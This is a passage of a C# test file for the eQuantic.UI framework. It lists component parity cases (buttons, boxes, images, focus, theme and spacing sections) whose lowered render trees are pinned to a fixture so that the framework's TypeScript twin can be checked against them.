using System.Runtime.CompilerServices;
using System.Text;
using System.Globalization;
using System.Text.Json;
using eQuantic.UI.Components;
using eQuantic.UI.Web;
using eQuantic.UI.Primitives;
using eQuantic.UI.Tests;
using FluentAssertions;

namespace eQuantic.UI.Web.Tests;

/// <summary>
/// COMPONENT PARITY (docs/COVERAGE-PLAN.md slice 4). Everything the conformance suite executes on
/// both sides is language-level: an expression, a statement, a LINQ chain. A COMPONENT had only
/// pins — which compare the twin's SOURCE, not what it produces — and Studio walks, which run one
/// side. So a twin could be transpiled perfectly and still lower to a different tree, and nothing
/// would say so; that is how "a stateful component returned as a build's ROOT lost its state"
/// reached the tree with a green suite.
///
/// This pins the LOWERED tree — tag, attributes, event names, children — for a canonical set of
/// components, into a fixture the vitest twin replays through its own lowering. The attribute
/// values carry the atomic class names, so the style hash is pinned across the two sides here too.
/// Refresh with EQ_UPDATE_PARITY_FIXTURE=1.
/// </summary>
public class ComponentParityFixtureTests
{
    private static ImageSource Photograph => new("/photo.jpg", 1200, 900);

    private static readonly IAppTheme Theme = PhotonTheme.Instance;

    /// <summary>A camera with a feed, which the web reaches by its id alone.</summary>
    private sealed class Feed : ICameraSession
    {
        public string Id => "feed";
        public int FrameWidth => 0;
        public int FrameHeight => 0;
        public byte[]? FrameBytes => null;
        public int FrameVersion => 0;
        public ImageData? Capture() => null;
        public void Dispose() { }
    }

    /// <summary>
    /// The components under parity, by NAME, each with the PRESSES that drive it. The twin spec
    /// builds the same names with the same arguments, and a name present on one side only fails
    /// the guard on the other.
    /// </summary>
    /// <remarks>
    /// A press is the index of a click handler in the lowered tree, in document order, invoked
    /// between one frame and the next. A component with no presses is one frame — its lowering —
    /// and one with presses is the lowering after each of them, which is where a twin whose state
    /// does not move shows up.
    /// </remarks>
    private static IEnumerable<(string Name, VisualNode Node, int[] Presses)> Cases() =>
    [
        ("text", new Text("hello", TypeRole.BodyM, Theme.TextPrimary), NoPresses),
        ("button-primary", new Button("Save"), NoPresses),
        ("button-ghost-small", new Button("Cancel", Variant.Ghost, SizeVariant.Small), NoPresses),
        ("switch-on", new Switch(true), NoPresses),
        ("switch-off", new Switch(false), NoPresses),
        ("progress-determinate", new ProgressBar(0.42f), NoPresses),
        ("progress-indeterminate", new ProgressBar(), NoPresses),
        ("avatar", new Avatar("EM", SizeVariant.Large, "Edgar"), NoPresses),
        // Empty initials fall back to the person glyph on both sides (#1613).
        ("avatar-empty-initials", new Avatar("", SizeVariant.Large), NoPresses),
        ("column-of-text", Stack(Space.S3, new Text("one", TypeRole.BodyM, Theme.TextPrimary),
                                           new Text("two", TypeRole.Label, Theme.TextPrimary)), NoPresses),
        ("button-in-column", Stack(Space.S2, new Button("A"), new Button("B", Variant.Outline)), NoPresses),
        // A CAP with no decided height, over a scroller: the box has to lower as a column on both
        // sides, or the scroller grows with its content and nothing scrolls (defect 4 of
        // docs/CODE-EDITOR-PLAN.md). Hydration adopts a node by its class hashes.
        ("capped-scroller", new Box(new BoxStyle { Width = SizeValue.Fill, MaxHeight = 120 },
            new ScrollView(Stack(Space.S2, new Text("one", TypeRole.BodyM, Theme.TextPrimary),
                new Text("two", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        // A box that states a least height and what fills it (#3108): the grid the box becomes is read off what the child lowered
        // to, before the box's states, whose classes come after its own; a control in one keeps its width; and a cap reaches what
        // fills a box that fills the capped one.
        ("least-height-filled", new Box(new BoxStyle { Width = SizeValue.Fill, MinHeight = 60,
            Hover = new StyleDiff { Background = Theme.SurfaceSubtle } }, Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("least-height-control", new Box(new BoxStyle { MinHeight = 60 },
            new Pressable(new Box(new BoxStyle { Width = 40, Height = SizeValue.Fill }), () => { }, "Press")), NoPresses),
        ("least-height-arms", new Box(new BoxStyle { MinHeight = 60 }, new AdaptiveNode(
            Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary)), new Row(gap: 0) { Height = SizeValue.Fill },
            new Link("/one", new Box(new BoxStyle { Width = 40, Height = SizeValue.Fill })))), NoPresses),
        ("least-height-arms-that-hug", new Box(new BoxStyle { MinHeight = 60, MaxHeight = 120 }, new AdaptiveNode(
            new Row(gap: 0), new Box(new BoxStyle { Clip = true }, new Text("one", TypeRole.BodyM, Theme.TextPrimary)),
            Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        ("capped-arms", new Box(new BoxStyle { MaxHeight = 120, Padding = EdgeInsets.All(8), Border = new Border(1, Theme.Border) }, new AdaptiveNode(
            new Pressable(new Text("one", TypeRole.BodyM, Theme.TextPrimary), () => { }, "Press"),
            new Box(new BoxStyle { Clip = true, MaxHeight = 300 }, new Text("one", TypeRole.BodyM, Theme.TextPrimary)),
            Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        ("capped-arms-within-steps", new Box(new BoxStyle { MaxHeight = 120, Padding = new EdgeInsets(0, S4, 0, TwiceS2), Border = new Border(1, Theme.Border) },
            new AdaptiveNode(new Box(new BoxStyle { Clip = true, MaxHeight = 300 }, new Text("one", TypeRole.BodyM, Theme.TextPrimary)),
                Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        ("capped-arms-of-the-window", new Box(new BoxStyle { MaxHeight = SizeValue.WindowMinus(88) }, new AdaptiveNode(
            new Box(new BoxStyle { Height = SizeValue.WindowMinus(0) }), new Overlay(new Text("Saved", TypeRole.BodyM, Theme.TextPrimary)),
            Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        ("filling-box-arms", new Box(new BoxStyle { Height = SizeValue.Fill, MinHeight = 60 }, new AdaptiveNode(
            new Link("/one", new Text("one", TypeRole.BodyM, Theme.TextPrimary)),
            new Box(new BoxStyle { Clip = true }, new Text("one", TypeRole.BodyM, Theme.TextPrimary)),
            Filling(new Text("one", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        ("capped-box-that-is-filled", new Box(new BoxStyle { MaxHeight = 120 }, new Box(new BoxStyle { Height = SizeValue.Fill },
            new ScrollView(new Text("one", TypeRole.BodyM, Theme.TextPrimary)))), NoPresses),
        // Content that FILLS its viewport (#1143), sideways inside a vertical one as a bounded code editor
        // nests them: each scroller is a flex line on its axis and its child grows and never shrinks. The
        // inner child is rigid, so its own `flex-shrink: 0` must stay one declaration on both sides.
        ("filled-scrollers", new ScrollView(new ScrollView(new Box(new BoxStyle { Width = 40 }), ScrollAxis.Horizontal)
        {
            FillViewport = true,
        })
        {
            Height = SizeValue.Fixed(120),
            FillViewport = true,
        }, NoPresses),
        // A hover that LIFTS a card, with every member a state can set (#504). CSS replaces
        // box-shadow whole, so the state writes the list again from its parts and the base's —
        // the elevation, the custom shadows, the inset highlight — and the background layers the
        // same way. Both sides must compose the same strings, or the hashes differ and hydration
        // does not recognise the server's classes. Simulated, the same diff lands on the base
        // declarations instead of under a pseudo-class, and the fixture pins that path too.
        ("box-hover-lift", HoverLift(), NoPresses),
        ("box-hover-lift-simulated",
            new Simulated(SimulatedState.Hovered | SimulatedState.Focused, HoverLift()), NoPresses),
        // A box's PATTERNS (#1937): a grid, a three-shape drawing tile (solid, inherited at 55%, a
        // two-stop run) and an image tile, under a gradient and a glow, with every member each kind
        // has set away from its default. The seven background lists and the data URL are written by
        // both producers, and their class hashes are what hydration recognises the server's markup by.
        ("box-patterns", BoxPatterns(), NoPresses),
        // A tile whose image differs by mode and by contrast, and an image tile with a dark source:
        // the variants are custom properties of the element, inline on both sides.
        ("box-pattern-themed", BoxPatternThemed(), NoPresses),
        // A CONTROL in every state (#508): its box's hover, and its focus and press in the families
        // that select under the control, with the ring's slot leading every shadow list. Simulated,
        // the press and the focus land on the base and the control is marked eq-focused.
        ("control-states", ControlStates(), NoPresses),
        ("control-states-simulated",
            new Simulated(SimulatedState.Pressed | SimulatedState.Focused, ControlStates()), NoPresses),
        // A picture of a DISABLED control: both producers mask the control's states for its subtree.
        ("control-states-disabled-simulated",
            new Simulated(SimulatedState.Pressed | SimulatedState.Focused, DisabledControlStates()), NoPresses),
        // A picture of a control holding another (#616): both producers picture the OUTER one, and the
        // inner control's boxes keep their real focus and press rules, as a real press stops there. The outer
        // one holds nothing else and lent itself to the inner, so the ring is the inner's (#2493).
        ("nested-control-simulated",
            new Simulated(SimulatedState.Pressed | SimulatedState.Focused, NestedControlStates()), NoPresses),
        // A pressable that lent itself to the one button it holds, pictured focused (#2493): the button is marked.
        ("lent-pressable-focused-simulated", new Simulated(SimulatedState.Focused,
            new Pressable(new IconButton(new Icon(Icons.Info), "Help"), () => { })), NoPresses),
        // A draggable resting OPEN over a box with its own transform, a colour fade and a hover that
        // lifts it (#511): the offset rides `translate` on both producers, beside the box's
        // `transform`, and its glide joins the box's transition list instead of replacing it.
        ("draggable-open", new Draggable(new Box(new BoxStyle
        {
            Width = 40, Height = 40, Background = Theme.Surface,
            Transform = Transform2D.Scale(0.5f),
            Transition = new TransitionSpec(StyleChannels.Colors),
            Hover = new StyleDiff { Transform = Transform2D.Translate(0, -2) },
        }), _ => { },
            axis: DragAxis.Horizontal,
            min: -80,
            max: 0,
            restOffset: -80), NoPresses),
        // What only the SDK draws or hears follows the direction (#1569), each under a right to left page and
        // each written the same on both producers: a glyph that matches the direction turns through the
        // sign the nearest [dir] sets, and one that does not is drawn as before; a horizontal rest is
        // written toward the END through the same sign, in pixels and normalized, and a vertical one is not.
        ("icon-matching-glyph-rtl", new Directionality(TextDirection.RightToLeft, new Icon(Icons.ChevronLeft)), NoPresses),
        ("icon-pack-glyph-rtl", new Directionality(TextDirection.RightToLeft,
            new Icon(new IconGlyph("arrowLeft", "M19 12H5m7-7-7 7 7 7", IconGlyphStyle.Stroke))), NoPresses),
        ("draggable-rest-px-rtl", new Directionality(TextDirection.RightToLeft,
            new Draggable(new Box(new BoxStyle { Width = 40, Height = 40, Background = Theme.Surface }), _ => { },
                axis: DragAxis.Horizontal,
                min: -96,
                max: 0,
                restOffset: -96)), NoPresses),
        ("draggable-rest-normalized-rtl", new Directionality(TextDirection.RightToLeft,
            new Draggable(new Box(new BoxStyle { Width = 40, Height = 40, Background = Theme.Surface }), _ => { },
                axis: DragAxis.Horizontal,
                min: 0,
                max: 1,
                restOffset: 0.25f,
                normalized: true)), NoPresses),
        ("draggable-rest-vertical-rtl", new Directionality(TextDirection.RightToLeft,
            new Draggable(new Box(new BoxStyle { Width = 40, Height = 40, Background = Theme.Surface }), _ => { },
                axis: DragAxis.Vertical,
                min: 0,
                max: 100,
                restOffset: 40)), NoPresses),
        // A drop area over a box that fills across: the same transparent div on both producers, the
        // fill passed through, and the four drag events declared by the server and attached by the client.
        ("drop-target", new DropTarget(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 }), _ => { }), NoPresses),
        ("drop-target-disabled", new DropTarget(new Box(new BoxStyle { Height = 40 }), _ => { }, enabled: false), NoPresses),
        // What a person can ask the menu of (#1531): the same transparent div, marked, with the request's event
        // declared by the server and attached by the client; and a panel opened at a point of its anchor.
        ("context-target", new ContextTarget(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 }), _ => { }), NoPresses),
        ("context-target-disabled", new ContextTarget(new Box(new BoxStyle { Height = 40 }), _ => { },
            enabled: false), NoPresses),
        // What hears the raw pointer (#1562): the same transparent div, marked with its behaviour, with the pointer's
        // event declared by the server and attached by the client.
        ("listener", new Listener(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 })), NoPresses),
        ("listener-opaque", new Listener(new Box(new BoxStyle { Height = 40 }), behavior: HitTestBehavior.Opaque), NoPresses),
        ("listener-translucent", new Listener(new Box(new BoxStyle { Height = 40 }),
            behavior: HitTestBehavior.Translucent), NoPresses),
        // A listener that holds the pointer for a drag carries the mark the pointer controller reads (#1664).
        ("listener-holds", new Listener(new Box(new BoxStyle { Height = 40 }), holdsPointer: true), NoPresses),
        // One that hears a trackpad's gesture carries the mark the controller tells it by, and the browser's own events
        // that would zoom the page (#1662).
        ("listener-pan-zoom", new Listener(new Box(new BoxStyle { Height = 40 }), onPointerPanZoomUpdate: _ => { }), NoPresses),
        // Gestures of the app's own (#1563): the same transparent div, its child's box being its box, on both producers.
        ("raw-gesture-detector", new RawGestureDetector(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 }), []), NoPresses),
        // The focus of a subtree (#1897): a transparent div marked for the focus manager's driver, with the event it is
        // asked for its node through, declared by the server and attached by the client. Around a box that holds no
        // control the host is a stop of its own; around a control it is none.
        ("focus", new Focus(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 })), NoPresses),
        ("focus-around-a-control", new Focus(new Pressable(new Box(new BoxStyle { Width = 40, Height = 40 }), () => { })), NoPresses),
        // A field that asks for the keyboard says so to the browser as the page is parsed, unless it may not have it (#1900).
        ("focus-autofocus-on-a-field", new Focus(new TextEntry("", null, "Name"), autofocus: true), NoPresses),
        ("focus-autofocus-on-a-field-that-may-not-take-it",
            new Focus(new TextEntry("", null, "Name"), autofocus: true, canRequestFocus: false), NoPresses),
        // Around a control nobody can use now it is none either (#1900): Tab goes past the field, and past what hears it.
        ("focus-around-a-disabled-field", new Focus(new TextEntry("", null, "Name", disabled: true)), NoPresses),
        ("focus-around-a-disabled-button", new Focus(
            new Pressable(new Box(new BoxStyle { Width = 40, Height = 40 }), () => { }, disabled: true)), NoPresses),
        ("focus-around-a-disabled-tree-item", new Focus(new Pressable(new Box(new BoxStyle { Width = 40, Height = 40 }), () => { },
            disabled: true, role: PressableRole.TreeItem, treePlace: new TreePlace(1, 1, 1))), NoPresses),
        ("focus-scope", new FocusScope(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 })), NoPresses),
        // A node that may not take the focus around no control is no stop: a press would focus a host with a tabindex.
        ("focus-that-may-not-take-the-focus",
            new Focus(new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 }), canRequestFocus: false), NoPresses),
        // A subtree faded along a gradient (#1938): the one wrapper with its mask-image, for each kind and each
        // size of an ellipse, a single stop (written twice), stops CSS moves up (written resolved), a hard step,
        // and a Fill child whose 100% and cap the wrapper carries. The strings are written by the server's OpacityGradientCss
        // and the twin's opacityGradientCss, and the atomic class names pin them to each other.
        ("opacity-mask-linear", new OpacityMask(new LinearOpacityGradient(135, [new(0, 1), new(1, 0)]),
            new Box(new BoxStyle { Width = SizeValue.Fill, Height = 40 })), NoPresses),
        ("opacity-mask-radial-hero", new OpacityMask(
            new RadialOpacityGradient(new(0.7f, 0.35f), RadialExtent.Fraction(0.7f, 0.7f), [new(0.35f, 1), new(0.76f, 0)]),
            new Box(new BoxStyle { Width = SizeValue.Fill, MaxWidth = 320, Height = SizeValue.Fill })), NoPresses),
        ("opacity-mask-closest-side", new OpacityMask(new RadialOpacityGradient(new(0.5f, 0.5f), RadialExtent.ClosestSide, [new(0, 1), new(1, 0)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("opacity-mask-farthest-side", new OpacityMask(new RadialOpacityGradient(new(0.2f, 0.9f), RadialExtent.FarthestSide, [new(0, 1), new(1, 0)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("opacity-mask-closest-corner", new OpacityMask(new RadialOpacityGradient(new(0.25f, 0.5f), RadialExtent.ClosestCorner, [new(0, 1), new(1, 0)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("opacity-mask-farthest-corner", new OpacityMask(new RadialOpacityGradient(new(0.5f, 0.5f), default, [new(0.055f, 1), new(0.325f, 0.2f)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("opacity-mask-dp-single-stop", new OpacityMask(new RadialOpacityGradient(new(0.5f, 0.5f), RadialExtent.Dp(120, 80.5f), [new(0.3f, 0.5f)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("opacity-mask-resolved-stops", new OpacityMask(new LinearOpacityGradient(90, [new(0.6f, 1), new(0.3f, 0)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("opacity-mask-hard-step", new OpacityMask(new LinearOpacityGradient(200.5f, [new(0, 1), new(0.5f, 0.75f), new(0.5f, 0.25f), new(1, 0)]),
            new Box(new BoxStyle { Width = 120, Height = 80 })), NoPresses),
        ("anchored-at", new Anchored(new Box(new BoxStyle { Width = 200, Height = 40 }), new Box(new BoxStyle { Width = 120, Height = 80 }),
            at: new Point(120, 30),
            open: true), NoPresses),
        // A pinned header's scrolled diff with every member (#506), through the builder a box's states use, over the
        // header's base, which draws no border: its bottom line is drawn with an inset shadow (#712).
        ("pinned-scrolled", new Pinned(new Box(new BoxStyle { Height = 40 }))
        {
            ScrolledStyle = new StyleDiff
            {
                Background = Brush.Layered(Theme.Surface, Brush.Linear(GradientDirection.ToRight, Theme.Surface, Theme.SurfaceSubtle)),
                Border = Border.Only(BorderSides.Bottom, 1, Theme.Border), Elevation = 2, Opacity = 0.9f, BackdropBlur = 24,
                Transform = Transform2D.Translate(0, -2), Shadows = [new ShadowSpec(0, 0, 12, 0, Theme.FocusRing)],
            },
            Transition = new TransitionSpec(StyleChannels.Colors),
        }, NoPresses),
        // The boxes inside a header follow its scroll (#1769), on a header with no scrolled style of
        // its own: the header-scrolled family, beside a hover on the same fill.
        ("header-scrolled-boxes", new Pinned(Stack(0,
            new Box(new BoxStyle
            {
                Width = 96, Height = 96,
                Transition = new TransitionSpec(StyleChannels.Opacity | StyleChannels.Transform),
                Scrolled = new StyleDiff { Opacity = 0, Transform = Transform2D.Scale(0.6f) },
            }),
            new Box(new BoxStyle
            {
                Width = 80, Height = 32, Background = Theme.SurfaceSubtle,
                Scrolled = new StyleDiff { Background = Theme.Surface },
                Hover = new StyleDiff { Background = Theme.SurfaceHighlight },
            }))), NoPresses),
        // A header that COLLAPSES (#1558): it pins above its offset by what it gives up, and carries the extent for the
        // runtime to publish the fraction by.
        ("pinned-collapsing", new Pinned(new Box(new BoxStyle { Height = 200 }), 56) { CollapseExtent = 144 }, NoPresses),
        // The boxes inside a header that COLLAPSES blend into their collapsed look (#1558): every member the diff can
        // name, interpolated on the header's fraction from the box's resting value, beside a hover on the same fill.
        // Simulated, a member the shown state sets is the state's, and the collapse leaves it be.
        ("header-collapsed-boxes", CollapsedBoxes(simulated: false), NoPresses),
        ("header-collapsed-boxes-simulated", CollapsedBoxes(simulated: true), NoPresses),
        // A hover's border is drawn in place of the box's (#506, #712): a side wider than the padding and the resting
        // border keeps the resting CSS width and draws the rest with an inset shadow, so the content stays.
        ("box-hover-border-edge", new Box(new BoxStyle
        {
            Width = 40, Height = 40, Border = Border.Only(BorderSides.Bottom, 1, Theme.Border),
            Hover = new StyleDiff { Border = Border.Only(BorderSides.Bottom, 2, Theme.Border) },
        }), NoPresses),
        // Where the padding holds the difference, the state writes CSS's border and takes it from the padding.
        ("box-hover-border-padded", new Box(new BoxStyle
        {
            Width = 40, Height = 40, Padding = new EdgeInsets(8, 4, 8, 4), Border = new Border(1, Theme.Border),
            Hover = new StyleDiff { Border = new Border(3, Theme.TextPrimary) },
            Focus = new StyleDiff { Border = Border.Only(BorderSides.Start, 4, Theme.FocusRing, BorderLine.Dashed) },
        }), NoPresses),
        // A border over the box and one outside it take no room: an outline, which a state replaces or hides.
        ("box-outline-border", new Column
        {
            new Box(new BoxStyle
            {
                Width = 40, Height = 40, Border = new Border(1, Theme.Border) { Overlay = true },
                Transition = new TransitionSpec(StyleChannels.Colors),
                Hover = new StyleDiff { Border = new Border(3, Theme.TextPrimary) { Overlay = true } },
                Pressed = new StyleDiff { Border = new Border(2, Theme.FocusRing) },
            }),
            new Box(new BoxStyle
            {
                Width = 40, Height = 40, Padding = EdgeInsets.All(8),
                Border = new Border(4, Theme.Border, BorderLine.Dotted) { Align = BorderAlign.Center },
                Hover = new StyleDiff { Border = default(Border) },
            }),
        }, NoPresses),
        // A control around wrappers that draw no box (#622): both producers mark the first
        // descendants that draw one, through an InView, every arm of an Adaptive and both images
        // of a light and dark pair, so the hit slop's lift reaches them.
        ("pressable-through-wrappers", Stack(Space.S2,
            new Pressable(new InView(LiftCard(), _ => { }), () => { }),
            new Pressable(new AdaptiveNode(LiftCard(), medium: LiftCard()), () => { }),
            new Pressable(new Image("/light.png", 40, 40, label: "logo", darkSource: "/dark.png"), () => { })),
            NoPresses),
        // A node that reports its child's size (#2067): a div that passes the child's fill and cap through, under a
        // control too, its marker the client's alone, and a stack reads through it to a layer that paints nothing.
        ("measured", Stack(Space.S2,
            new Measured(new Box(new BoxStyle { Width = SizeValue.Fill, MaxWidth = 320, Height = 40 }), _ => { }),
            new Pressable(new Measured(LiftCard(), _ => { }), () => { }),
            MeasuredLayer()),
            NoPresses),
        // An image's box, written before its file arrives (#682), row by row of the table, with a dark pair, a zoomed
        // filling picture, and a control around a filling one, which stretches with it.
        ("image-two-numbers", new Image("/a.png", 320, 200), NoPresses),
        ("image-width-alone", new Image(new ImageSource("/portrait.jpg", 1080, 1447), 540), NoPresses),
        ("image-height-alone", new Image(new ImageSource("/logo.svg", 132, 35), height: 28), NoPresses),
        ("image-neither", new Image(new ImageSource("/a.png", 240, 160)), NoPresses),
        ("image-filling", new Image(Photograph, SizeValue.Fill, aspectRatio: 4f / 5), NoPresses),
        ("image-fill-height-alone", new Image(Photograph, height: SizeValue.Fill), NoPresses),
        ("image-window-width", new Image(Photograph, SizeValue.WindowMinus(200), aspectRatio: 4f / 5), NoPresses),
        ("image-fill-and-number", new Image(Photograph, SizeValue.Fill, 200), NoPresses),
        ("image-fill-both-no-aspect", new Image("/a.png", SizeValue.Fill, SizeValue.Fill), NoPresses),
        ("image-zoomed-filling", new Image(Photograph, SizeValue.Fill, cornerRadius: new CornerRadii(24),
            focalPoint: new Point(0.3f, 0.7f), zoom: 1.5f, aspectRatio: 4f / 5), NoPresses),
        ("image-dark-pair-filling", new Image(Photograph, SizeValue.Fill, label: "Chart",
            darkSource: new ImageSource("/photo-dark.jpg", 1200, 900)), NoPresses),
        ("image-filling-in-a-control", new Pressable(new Image(Photograph, SizeValue.Fill), () => { }), NoPresses),
        // A value that moves (#1559): the child built for the value the node appears at, in a wrapper that
        // draws no box, and a control around it reads the fill and the cap of what it built.
        ("animated-builder", new AnimatedBuilder(1,
            value => new Text(value == 0 ? "at start" : "after", TypeRole.BodyM, Theme.TextPrimary), from: 0), NoPresses),
        ("pressable-through-animated-builder",
            new Pressable(new AnimatedBuilder(1, _ => LiftCard(), from: 0), () => { }), NoPresses),
        ("pressable-around-capped-animated-builder", new Pressable(new AnimatedBuilder(1,
            _ => new Box(new BoxStyle { Width = SizeValue.Fill, MaxWidth = 640, Height = 40 }), from: 0), () => { }), NoPresses),
        // A Hero (#1561): its child and nothing else, so neither producer marks it, and a control around it reads the
        // fill and the cap of what it holds.
        ("hero", new Hero("photo", new Text("shown", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("pressable-around-capped-hero", new Pressable(new Hero("photo",
            new Box(new BoxStyle { Width = SizeValue.Fill, MaxWidth = 640, Height = 40 })), () => { }), NoPresses),
        // A state that leaves nothing to draw writes the ring's slot alone: a hover that sets the
        // elevation to 0 over a box whose only shadow was its elevation.
        ("box-hover-drops-shadow", new Box(new BoxStyle
        {
            Width = 40, Height = 40, Elevation = 2,
            Hover = new StyleDiff { Elevation = 0 },
        }), NoPresses),
        // A subtree that reads RIGHT TO LEFT (#1568): its host draws no box and says dir, a padding larger at
        // its start and a border at its start alone are written as logical CSS, a symmetric one keeps the
        // physical shorthand, and a child positioned at its start is measured from the inline start.
        ("directionality-rtl", new Directionality(TextDirection.RightToLeft, StartAndEnd()), NoPresses),
        ("directionality-ltr", new Directionality(TextDirection.LeftToRight, StartAndEnd()), NoPresses),
        // A section that names its own faces (#2300): its theme writes a face scope on its child's own element, the
        // marker class and the two face variables as atomic classes, and nothing where its faces are the ones in
        // effect. Of two sections on one element the inner one is written, and a mono text keeps its own face.
        ("theme-faces-differ", new Primitives.Theme(SubtreeFacesTheme.Section(Theme), FacedLines()), NoPresses),
        ("theme-faces-equal", new Primitives.Theme(new SubtreeFacesTheme(Theme, text: null, mono: null), FacedLines()), NoPresses),
        ("theme-faces-nested", new Primitives.Theme(SubtreeFacesTheme.Section(Theme),
            new Primitives.Theme(new SubtreeFacesTheme(Theme, new FontFamily("Newsreader"), SubtreeFacesTheme.VictorMono),
                new Text("Pricing", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("theme-faces-mono-child", new Primitives.Theme(SubtreeFacesTheme.Section(Theme),
            new Text("let x = 1;", TypeRole.BodyM, Theme.TextPrimary, mono: true)), NoPresses),
        // Sections on different elements (#2300): one going back to the app's faces inside a branded one writes its
        // scope back to them, and after it the branded faces are in effect again, so a section naming them writes nothing.
        ("theme-faces-nested-apart", new Primitives.Theme(SubtreeFacesTheme.Section(Theme), Stack(Space.S2,
            new Primitives.Theme(new SubtreeFacesTheme(Theme, text: null, mono: null),
                Stack(Space.S2, new Text("inside", TypeRole.BodyM, Theme.TextPrimary))),
            new Text("after", TypeRole.BodyM, Theme.TextPrimary),
            new Primitives.Theme(SubtreeFacesTheme.Section(Theme), new Text("again", TypeRole.BodyM, Theme.TextPrimary)))),
            NoPresses),
        // A section that states another spacing scale (#2448): its theme writes a space scope on its child's own element, the
        // marker and the ten variables a step is written through as atomic classes, and nothing where its scale is the one in
        // effect. Of two sections on one element the inner one is written, and one going back to the default scale inside
        // another writes the default's variables.
        ("theme-spacing-differ", new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(6)), FacedLines()), NoPresses),
        ("theme-spacing-equal", new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(4)), FacedLines()), NoPresses),
        ("theme-spacing-nested", new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(6)),
            new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(8)),
                new Text("Pricing", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("theme-spacing-nested-apart", new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(6)), Stack(Space.S2,
            new Primitives.Theme(Theme, Stack(Space.S2, new Text("inside", TypeRole.BodyM, Theme.TextPrimary))),
            new Text("after", TypeRole.BodyM, Theme.TextPrimary),
            new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(6)), new Text("again", TypeRole.BodyM, Theme.TextPrimary)))),
            NoPresses),
        // A STEP in every member of the layout vocabulary that takes a distance (#2468), one and two of a rung, each in
        // a section on a grid of six: both producers write the variable, or a calc of it, the same.
        ("space-flex", OnSix(new Column(gap: S4, padding: new EdgeInsets(S4, TwiceS2, 8, new Space(SpaceStep.S3, 1.5f)))
        {
            Leaf(), Spacer.Fixed(S4),
            new Row(gap: TwiceS2, wrap: true, runGap: S4, padding: EdgeInsets.Symmetric(S4, 0)) { Leaf(), Spacer.Fixed(TwiceS2) },
            new Column(gap: 4, wrap: true, runGap: S4) { Leaf() },
        }), NoPresses),
        ("space-box", OnSix(new Box(new BoxStyle { Padding = EdgeInsets.All(S4) },
            new Box(new BoxStyle { Padding = new EdgeInsets(S4, 8, S4, TwiceS2) }, Leaf()))), NoPresses),
        ("space-grid", OnSix(Cells(new Grid([GridTrack.Flex(1), GridTrack.Flex(1)], gap: S4, rowGap: TwiceS2)
            { Padding = EdgeInsets.Symmetric(0, S4) }, Leaf(), Cells(new Grid([GridTrack.Flex(1)], gap: TwiceS2), Leaf()))), NoPresses),
        ("space-positioned", OnSix(new Primitives.Stack
        {
            Children =
            {
                new Positioned(Leaf(), top: S4, start: -S4),
                new Positioned(Leaf(), end: TwiceS2, bottom: -S4) { EndFraction = 0.3f, BottomFraction = 0.5f },
                new Positioned(Leaf(), top: new Space(SpaceStep.S4, 0)) { TopFraction = 0.5f },
            },
        }), NoPresses),
        ("space-pinned", OnSix(Stack(0, new Pinned(Leaf(), S4), new Pinned(Leaf(), TwiceS2) { CollapseExtent = 40 })), NoPresses),
        ("space-anchored", OnSix(Stack(0, new Anchored(Leaf(), Leaf(), gap: S4, open: true),
            new Anchored(Leaf(), Leaf(), AnchorPlacement.TopStart, gap: TwiceS2, openOnHover: true),
            new Anchored(Leaf(), Leaf(), at: new Point(3, 5), gap: S4, open: true))), NoPresses),
        ("space-safe-area", OnSix(new SafeArea(Leaf(), SafeEdges.Top) { Extra = new EdgeInsets(S4, TwiceS2, 0, 8) }), NoPresses),
        ("space-divider", OnSix(new Divider(DividerInset.Leading) { LeadingInset = S4 }), NoPresses),
        // An indent is divided by, so it is the number the scale in effect gives it: 24 on the grid of six, 32 in a
        // section on eight inside it.
        ("space-sortable", OnSix(Stack(0, Outline("six"), new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(8)), Outline("eight")))), NoPresses),
        // A section of other colours (#2310, #2311): the marker, one class with every colour of its theme, and its ink where no
        // foreground is in effect. A literal in it is read back through ITS colours, a box's foreground above it wins, a
        // foreground only a hover says reaches it through the cascade, and of two sections on one element the nearest is
        // written. The page's theme inside another writes its colours back, and one of the same colours writes nothing.
        ("theme-colours-differ", new Primitives.Theme(BrandColours, ColouredLines()), NoPresses),
        ("theme-colours-equal", new Primitives.Theme(Theme.With(list: new ListTheme { ItemHeight = 61 }), ColouredLines()), NoPresses),
        ("theme-colours-nested", new Primitives.Theme(BrandColours, new Primitives.Theme(StatedColours, new Text("Pricing"))), NoPresses),
        ("theme-colours-nested-apart", new Primitives.Theme(StatedColours, Stack(Space.S2,
            new Primitives.Theme(Theme, ColouredLines()), new Text("after"),
            new Primitives.Theme(StatedColours, new Text("again")))), NoPresses),
        ("theme-colours-under-a-foreground", new Box(new BoxStyle { Foreground = Theme.LinkColor },
